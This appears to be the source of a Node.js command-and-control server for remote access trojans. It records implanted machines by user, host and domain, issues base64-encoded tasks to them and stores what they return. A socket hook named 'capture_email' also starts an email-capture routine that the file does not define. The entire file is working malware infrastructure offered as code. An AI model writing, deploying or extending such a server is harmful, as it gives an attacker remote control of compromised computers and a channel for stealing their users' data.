import fs from "fs"
import stream from "stream"
import dateFormat from "dateformat/lib/dateformat.js"
import Fastify from 'fastify'
import fastify_oas from 'fastify-oas'
import fastify_cookie from 'fastify-cookie'
import fastify_io from 'fastify-socket.io'
const fastify = Fastify({
  logger: false,
  bodyLimit: 19922944
})

//add a wildcard type handler for all unsupported types
fastify.addContentTypeParser('*', function (req, payload, done) {
  var data = ''
  payload.on('data', chunk => { data += chunk })
  payload.on('end', () => {
    done(null, data)
  })
})

fastify.register(fastify_io, {})
fastify.register(fastify_cookie)

// Import Swagger Options
import swagger from './swagger.js'

// Register Swagger
//New Open API Standard
fastify.register(fastify_oas, swagger)

//database setup
import Database from 'better-sqlite3'
import { resolve } from "path"
const db = new Database('./db/nest.db', { verbose: console.log })

let implant_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS implants (
    id TEXT PRIMARY KEY,
    code TEXT,
    language TEXT,
    task_type TEXT
  )
`)
implant_setup.run()

let rat_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS rats (
    id TEXT PRIMARY KEY,
    imp_id TEXT,
    domain TEXT,
    host TEXT,
    user TEXT,
    first_seen INTEGER,
    last_seen INTEGER
  )
`)
rat_setup.run()

let task_setup = db.prepare(`
  CREATE TABLE IF NOT EXISTS tasks (
    id TEXT PRIMARY KEY,
    rat_id TEXT,
    module TEXT,
    parameters TEXT,
    output TEXT,
    scheduled_at INTEGER,
    completed_at INTEGER
  )
`)
task_setup.run()

//Create object to store active implant handlers
var active_implant_handlers = {}

//Task Handler Constructor
class TaskHandler {
  constructor(task) {
    this.task = task
  }
  getTask = async function (req, res) {
    let payload = this.task.parameters
    let instruction = Buffer.from(payload).toString('base64')
    //add our task id to the payload
    instruction = `${this.task.id}:${instruction}`
    res.send(instruction)
  }
  taskIO = async function (req, res) {
    console.log(`Task:${this.task.id} reponded with ${Buffer.from(req.body, 'base64').toString('utf8')}`);
    let task_io = db.prepare(`UPDATE tasks SET (output, completed_at) = ($output, $completed_at) WHERE id = $task_id`)
    task_io.run({ task_id: this.task.id, output: Buffer.from(req.body, 'base64').toString('utf8'), completed_at: Date.now() })
    res.type('text/plain').send('success')
    delete active_implant_handlers[this.task.id]
  }
}

fastify.route({
  method: ['GET'],
  url: '/rats',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of active RATs',
    tags: ['Rat'],
    summary: 'get a list of active RATs',
    response: {
      200: {
        description: 'Successful response',
        type: 'array'
      }
    }
  },
  handler: async function (req, reply) {
    //Get a list of active RATs that have been seen in the last 15 minutes
    let rats = db.prepare(`SELECT * FROM rats WHERE last_seen > ?`).all(Date.now() - 15 * 60 * 1000)  //15 minutes
    reply.type('application/json').send(rats)
  }
})

fastify.route({
  method: ['GET'],
  url: '/rats/:rat_info/get_task',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Get a list of active RATs',
    tags: ['Rat'],
    summary: 'get a list of active RATs',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let rat_info = Buffer.from(req.params.rat_info, 'base64').toString('utf8')
    let rat_id = rat_info.split(':')[0]
    let imp_id = rat_info.split(':')[1]
    let user = rat_info.split(':')[2]
    let host = rat_info.split(':')[3]
    let domain = rat_info.split(':')[4]
    console.log(rat_id)
    //Check if rat already exists
    let rat_check = db.prepare(`SELECT * FROM rats WHERE id = $rat_id`)
    let rat_check_result = rat_check.get({ rat_id })
    if (rat_check_result) {
      //Update last seen
      let rat_update = db.prepare(`UPDATE rats SET last_seen = $last_seen WHERE id = $rat_id`)
      rat_update.run({ rat_id, last_seen: Date.now() })
      //Check if the rat has a task waiting
      let get_current_task = db.prepare(`SELECT id, parameters FROM tasks WHERE completed_at=0 AND rat_id=$rat_id`)
      let current_task = get_current_task.get({ rat_id: rat_id })
      if (current_task != undefined) {
        let task_id = current_task.id
        console.log(current_task)
        active_implant_handlers[task_id] = new TaskHandler(current_task)
        active_implant_handlers[task_id].getTask(req, reply)
      } else {
        reply.type('text/plain').send('')
      }
    } else {
      //Create new rat in the DB
      let new_rat = db.prepare(`INSERT INTO rats (id, imp_id, domain, host, user, first_seen, last_seen) VALUES ($rat_id, $imp_id, $domain, $host, $user, $first_seen, $last_seen)`)
      let first_seen = new Date().getTime()
      let last_seen = first_seen
      new_rat.run({ rat_id, imp_id, domain, host, user, first_seen, last_seen })
      console.log(`New rat ${rat_info}`)
      reply.type('text/plain').send('')
    }
  }
})
fastify.route({
  method: ['POST'],
  url: '/tasks/:task_id/task_io',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Send a task output to the server, and potentially send additional data',
    tags: ['Task'],
    summary: 'Maintain IO for an active Task',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let task_id = req.params.task_id;
    active_implant_handlers[task_id].taskIO(req, reply)
    // console.log(`Task:${task_id} reponded with ${Buffer.from(req.body, 'base64').toString('utf8')}`);
    // let task_io = db.prepare(`UPDATE tasks SET (output, completed_at) = ($output, $completed_at) WHERE id = $task_id`)
    // task_io.run({ task_id: task_id, output: Buffer.from(req.body, 'base64').toString('utf8'), completed_at: Date.now() })
    // reply.type('text/plain').send('success')
  }
})

fastify.route({
  method: ['POST'],
  url: '/rats/:rat_id/add_task',
  schema: {
    security: [{ cookieAuth: [] }],
    description: 'Add a task for a RAT',
    tags: ['Rat'],
    summary: 'schedule a task for a RAT',
    response: {
      200: {
        description: 'Successful response',
        type: 'string'
      }
    }
  },
  handler: async function (req, reply) {
    let task_id = Math.random().toString(36).slice(2).substring(0, 6)
    let rat_id = req.params.rat_id;
    let new_task = req.body
    let add_task = db.prepare(`
      INSERT INTO tasks (id, rat_id, parameters, scheduled_at, completed_at) 
      VALUES ($id, $rat_id, $parameters, $scheduled_at, $completed_at)
  `)
    add_task.run({
      id: task_id,
      rat_id: rat_id,
      parameters: new_task,
      scheduled_at: Date.now(),
      completed_at: 0
    })
    reply.type('text/plain').send('added task')
  }
})

fastify.ready(function (err) {
  if (err) throw err
  fastify.io.on('connect', function (socket) {
    console.info('Socket connected!', socket.id)
    socket.on("capture_email", function (data) {
      console.log("capturing email")
      captureMail(fastify.io)
      fastify.io.emit("capture_started", {})
    })
  })
})

// Run the server!
const start = async () => {
  fastify.listen(1337, (err) => {
    if (err) {
      fastify.log.error(err)
      process.exit(1)
    }
    console.log(`server listening on ${fastify.server.address().port}`)
  })
}
start()
